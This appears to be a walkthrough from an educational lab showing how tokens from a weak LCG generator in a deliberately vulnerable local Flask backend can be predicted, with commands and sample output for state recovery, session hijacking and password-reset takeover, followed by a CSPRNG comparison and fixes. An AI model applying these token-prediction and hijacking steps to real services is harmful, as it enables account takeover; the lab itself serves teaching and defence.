# Attack Demonstration

## Complete Attack Walkthrough

This document provides a step-by-step guide to executing the RNG prediction attack.

---

## Prerequisites

1. **Python 3.8+** installed
2. **Dependencies** installed:
   ```bash
   pip install flask flask-cors requests z3-solver scipy matplotlib numpy
   ```

---

## Step 1: Launch Vulnerable Backend

```bash
cd vulnerable_backend
python app.py
```

**Expected Output**:
```
======================================================================
 VULNERABLE RISK CONTROL BACKEND
======================================================================
[!] Server started at: 2026-02-07T14:30:00
[!] RNG seeded with: 1738934400
[!] WARNING: This system uses WEAK RNG - For education only!
======================================================================

[+] Test Credentials:
    alice / password123
    bob / qwerty
    admin / admin

[+] API running on http://127.0.0.1:5000
======================================================================
```

**Verification**:
```bash
curl http://127.0.0.1:5000/
```

Should return API information.

---

## Step 2: Collect Tokens

```bash
cd ../attack-tools
python token_collector.py
```

**What This Does**:
1. Creates 20 test user accounts
2. Each account creation triggers session token generation
3. Collects all tokens for analysis
4. Saves data to `../results/collected_tokens.json`

**Expected Output**:
```
==============================================================
TOKEN COLLECTION TOOL
==============================================================

[+] Server is running
[+] Server started at: 2026-02-07T14:30:00
[+] Seed value: 1738934400
[+] RNG type: Linear Congruential Generator (LCG)

[+] Starting token collection...
[+] Collecting 20 tokens...
    [1/20] Collected: 4f2a1b3c5d7e9f...
    [2/20] Collected: 8a9b0c1d2e3f4a...
    ...
    [20/20] Collected: 7b8c9d0e1f2a3b...

[+] Collection complete: 20 tokens

==============================================================
TOKEN ANALYSIS
==============================================================

[+] Total bytes collected: 320
[+] Unique byte values: 253/256
[+] Average byte value: 128.4 (expected: 127.5)

[+] First 5 tokens:
    1. 4f2a1b3c5d7e9f1a2b3c4d5e6f7a8b9c
    2. 8a9b0c1d2e3f4a5b6c7d8e9f0a1b2c3d
    ...

[+] Saved to ../results/collected_tokens.json
[+] Token sequences ready for state recovery attack
[+] Run 'python state_recovery.py' to recover RNG state
```

**Files Created**:
- `../results/collected_tokens.json` - Raw token data

---

## Step 3: Recover RNG State

```bash
python state_recovery.py
```

**What This Does**:
1. Loads collected tokens
2. Extracts LCG outputs from token hex strings
3. Uses mathematical analysis to recover internal state
4. Verifies recovery by predicting known tokens
5. Generates predictions for future tokens

**Expected Output**:
```
======================================================================
 LCG STATE RECOVERY ATTACK
======================================================================

[+] Loaded 20 tokens
[+] Extracted 40 LCG outputs

======================================================================
METHOD 1: Direct State Recovery
======================================================================

[+] Attempting state recovery...
    X1 = 1325462891
    X2 = 2048573921
[+] SUCCESS! Outputs match LCG pattern
    Recovered state: 1325462891

[+] Verifying state recovery...
    Output 1: ✓ (predicted: 2048573921, actual: 2048573921)
    Output 2: ✓ (predicted: 3192847562, actual: 3192847562)
    Output 3: ✓ (predicted: 893421748, actual: 893421748)
    ...

[+] Accuracy: 10/10 (100.0%)

======================================================================
PREDICTING FUTURE TOKENS
======================================================================

[+] Generating predictions...

[+] Predicted next 5 session tokens:
    1. a3b4c5d6e7f8901234567890abcdef12
    2. 34567890abcdef1234567890abcdef23
    3. cdef1234567890abcdef1234567890ab
    4. 567890abcdef1234567890abcdef1234
    5. 90abcdef1234567890abcdef12345678

[+] Results saved to state_recovery_results.json

[!] ATTACK SUCCESS!
[!] RNG state fully recovered - all future outputs predictable
```

**Files Created**:
- `../results/state_recovery_results.json` - Recovered state and predictions

---

## Step 4: Exploit the System

```bash
python predictor.py
```

**Interactive Menu**:
```
======================================================================
 TOKEN PREDICTION & EXPLOITATION
======================================================================

[+] Loaded recovered state: 1325462891

[+] Previously predicted tokens:
    1. a3b4c5d6e7f8901234567890abcdef...
    2. 34567890abcdef1234567890abcdef...
    3. cdef1234567890abcdef123456789...

======================================================================
GENERATING REAL-TIME PREDICTIONS
======================================================================

[+] Next 3 tokens that will be generated:
    1. a3b4c5d6e7f8901234567890abcdef12
    2. 34567890abcdef1234567890abcdef23
    3. cdef1234567890abcdef1234567890ab

======================================================================
INTERACTIVE VERIFICATION
======================================================================

[?] Choose an option:
    1. Auto-demonstrate hijacking attack
    2. Verify a specific prediction
    3. Just show predictions (no attack)

Your choice [1]:
```

**Choose Option 1** for full attack demonstration:

```
======================================================================
DEMONSTRATING SESSION HIJACKING ATTACK
======================================================================

[+] Step 1: Predicting next session token...
    Predicted: a3b4c5d6e7f8901234567890abcdef12

[+] Step 2: Triggering server to create new user...
    Server generated: a3b4c5d6e7f8901234567890abcdef12

[+] Step 3: Verifying prediction...
    ✓ PREDICTION SUCCESS! Tokens match!

[+] Step 4: Attempting session hijack...
    ✓ SESSION HIJACKED!
    ✓ Logged in as: Hello victim_1738934567!
    ✓ Protected data: This is protected information.

======================================================================
ATTACK SUCCESSFUL!
======================================================================

[!] Impact Assessment:
    ✓ Attacker can predict ANY future session token
    ✓ Complete bypass of session authentication
    ✓ No need to steal existing sessions - can pre-compute them
    ✓ Attack works for password reset tokens too

[!] Risk Rating: CRITICAL
```

**Files Created**:
- `../results/exploitation_results.json` - Attack results

---

## Step 5: Verify Against Secure Backend

### Launch Secure Backend (in new terminal)

```bash
cd secure-backend
python app.py
```

**Note**: Runs on port 5001 (different from vulnerable backend)

### Attempt Same Attack

```bash
# Modify predictor.py to target port 5001
# Or manually test with curl

curl -X POST http://127.0.0.1:5001/verify-prediction \
  -H "Content-Type: application/json" \
  -d '{"predicted_token": "a3b4c5d6e7f8901234567890abcdef12"}'
```

**Expected Result**:
```json
{
  "predicted": "a3b4c5d6e7f8901234567890abcdef12",
  "match": false,
  "message": "Prediction failed (as expected with CSPRNG)",
  "note": "With CSPRNG, prediction success probability is 1 in 2^256"
}
```

**Success Rate**: 0% (as expected)

---

## Step 6: Statistical Analysis

```bash
cd ../statistical-analysis
python randomness_tests.py
```

**Output**:
```
======================================================================
 STATISTICAL RANDOMNESS COMPARISON
======================================================================

[+] Testing WEAK LCG (Vulnerable Backend)...
    Loaded 320 bytes from LCG
    Results: 4/5 tests passed
    Pass rate: 80.0%

[+] Testing SECURE CSPRNG...
    Results: 5/5 tests passed
    Pass rate: 100.0%

======================================================================
 DETAILED TEST RESULTS
======================================================================

Test                                Weak LCG        Secure CSPRNG
----------------------------------------------------------------------
Frequency (Monobit)                 ✓ PASS          ✓ PASS
Runs                                ✓ PASS          ✓ PASS
Serial (2-bit patterns)             ✓ PASS          ✓ PASS
Byte Frequency                      ✗ FAIL          ✓ PASS
Kolmogorov-Smirnov                  ✓ PASS          ✓ PASS

======================================================================
 SUMMARY
======================================================================

⚠️  CRITICAL INSIGHT:
    Both systems may pass statistical tests!
    Statistical randomness ≠ Cryptographic security

    ✗ LCG: Statistically random but PREDICTABLE
    ✓ CSPRNG: Statistically random AND unpredictable
```

---

## Step 7: Generate Visualizations

```bash
python comparison_charts.py
```

**Generated Files**:
1. `../results/byte_distribution.png`
2. `../results/statistical_tests_comparison.png`
3. `../results/security_comparison.png`
4. `../results/attack_success_rate.png`

---

## Manual Testing

### Test 1: Login with Predicted Token

```bash
# 1. Predict next token
TOKEN=$(python -c "from predictor import TokenPredictor; p = TokenPredictor(1325462891); print(p.generate_token())")

# 2. Wait for server to generate that token (create user)
curl -X POST http://127.0.0.1:5000/create-test-user \
  -H "Content-Type: application/json" \
  -d '{"username": "victim123"}'

# 3. Use predicted token to access protected resource
curl -X GET http://127.0.0.1:5000/protected \
  -H "X-Session-Token: $TOKEN"
```

### Test 2: Timing Analysis

```python
import time
import requests

# If you know server start time, you can recreate the seed
server_start = 1738934400  # From /server-info endpoint

# Try all seeds within ±60 seconds
for offset in range(-60, 61):
    seed = server_start + offset
    # Test if this seed produces observed tokens
    # ...
```

---

## Attack Variations

### Variation 1: Password Reset Token Hijacking

```bash
curl -X POST http://127.0.0.1:5000/reset-password \
  -H "Content-Type: application/json" \
  -d '{"username": "admin"}'
```

Then use predicted token to reset admin password.

### Variation 2: Batch Account Takeover

```python
# Predict next 1000 tokens
# Wait for legitimate users to create accounts
# Hijack all sessions
```

### Variation 3: Offline Attack

```python
# Collect tokens over time
# Perform state recovery offline
# Return days later with predictions
```

---

## Defense Verification

### Test 1: Attack Secure Backend

```bash
cd attack-tools
# Point to port 5001
python predictor.py
```

**Expected**: 0% success rate

### Test 2: Token Entropy Analysis

```python
import secrets

# Generate 1000 tokens
tokens = [secrets.token_hex(32) for _ in range(1000)]

# Check for duplicates
duplicates = len(tokens) - len(set(tokens))
print(f"Duplicates: {duplicates}")  # Should be 0

# Check collision probability
# With 256-bit tokens, collision probability ≈ 0
```

---

## Cleanup

```bash
# Stop servers
Ctrl+C

# Remove generated data (optional)
rm -rf ../results/*.json
rm -rf ../results/*.png
```

---

## Troubleshooting

### Issue: "Cannot connect to server"
**Solution**: Ensure Flask app is running on correct port

### Issue: "Z3 solver failed"
**Solution**: Z3 is optional - Method 1 (direct recovery) should work

### Issue: "Predictions don't match"
**Solution**: Ensure state is correctly synchronized with server

### Issue: "Statistical tests fail"
**Solution**: Need more data - collect 50+ tokens

---

## Key Takeaways

1. **10 tokens** are sufficient to recover LCG state
2. **<1 second** to perform cryptanalysis
3. **100% accuracy** in prediction
4. **CSPRNG** makes attack infeasible
5. **Statistical tests** don't detect this vulnerability

---

## Real-World Implications

**Vulnerable Systems**:
- Legacy web applications using `rand()`
- IoT devices with weak RNG
- Gaming platforms (slot machines, loot boxes)
- Mobile apps using predictable session IDs

**Attack Cost**:
- Time: Minutes
- Resources: Laptop
- Skill: Intermediate programming

**Defense Cost**:
- Code change: 1 line (`random` → `secrets`)
- Performance impact: Negligible
- Deployment: Minutes

**Conclusion**: No excuse for using weak RNG in 2026.
